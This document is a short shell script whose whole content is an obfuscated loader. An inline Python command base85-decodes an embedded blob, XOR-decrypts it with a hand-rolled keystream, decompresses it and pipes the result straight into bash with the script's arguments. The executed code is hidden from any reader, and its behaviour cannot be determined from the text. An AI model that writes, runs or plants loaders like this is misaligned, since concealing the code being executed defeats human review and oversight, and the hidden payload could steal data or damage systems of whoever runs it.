#!/bin/sh
exec python3 -c 'import base64,gzip,subprocess,sys;d=base64.b85decode("".join(sys.stdin.read().split()));s=2654435769;o=bytearray();[exec("global s;s^=s<<13;s&=4294967295;s^=s>>17;s^=s<<5;s&=4294967295;o.append(b^((s>>24)&255)^(i&255))") for i,b in enumerate(d)];sys.exit(subprocess.run(["bash","-s","--"]+sys.argv[1:],input=gzip.decompress(bytes(o))).returncode)' "$@" <<'X'
PHJ%i;zj9_qC=ggJO$Z&3L5K4D1`?x`Lkc9X!Mr47h%88dJT#$m4y&zE(>r{pqA-+Nkf(Mxa>+|0gKMY400%n#=sIOrdk4ZaG|%$
gqsPPmSrVC8Eq1<2fO38wjgEv(ux9Ab4xKbAOGQ&U7jPW?h3#DBoqJF&S^i(wrdr~M-G_1%mFDP>~c*+E<TUU=|iqdEOJ;eH;rU$
gOW88d)S!suEzslda}3lv>N3ZXL$M#;bG554~?K)DHHL}+{mHNb+w_Nb3$&6UKI4_Wy@cI2)x*UIT@Z&*a@{5|A}(e%XNbMOU_Ar
zNZU5u8gnwg(ak`9X^V9Q^)aSMi_8&DJurpjQV(qT22Ji;2qd#)MQW+33)Nx#gai7Wkq32?kz(#?%TrJ`iUCmp+5yF&M3G`cn$h8
0=RyD^qjggt=tUsEyJ<V-{PgaaFt3+E<d7EU19y?HE)E+_I`fAWm7#bH(<p;kNf+Prj1JalReVJ;j5M}AwLj$U8qG1s4u&&g@7nH
-SmglTNZkMq>i6PRDEz9TKrXj04fe<gLB#b7NDLNSN_`pi8Rd0PNdsvZ;ZS6MqPfAol9cIf&!_q{d|*4HeSZ}pY^8x+@EgsKdVrG
*cnU|4)(g@1d$PKDxMtoB7=9qL53h{h~34pTW@*slj!fEbMQL0PA0IZYCwoI&JS*c&X48FUk+9B90p0w0oCdm7L}0NQs`%UiUm4x
eQdT3us0?4>Nu}uBm_AE0sCO~G!d%MC;O`ank^z*f@nGtKHApLL3b($pKRn15VlqD{2?U3#t`<~Izy|aaek-NoA>BdiKTHJ##(9R
(s0%N!wa5JqzIEw*PJSB6l}zT3QR;a%;8OUJ0ZID6a
X
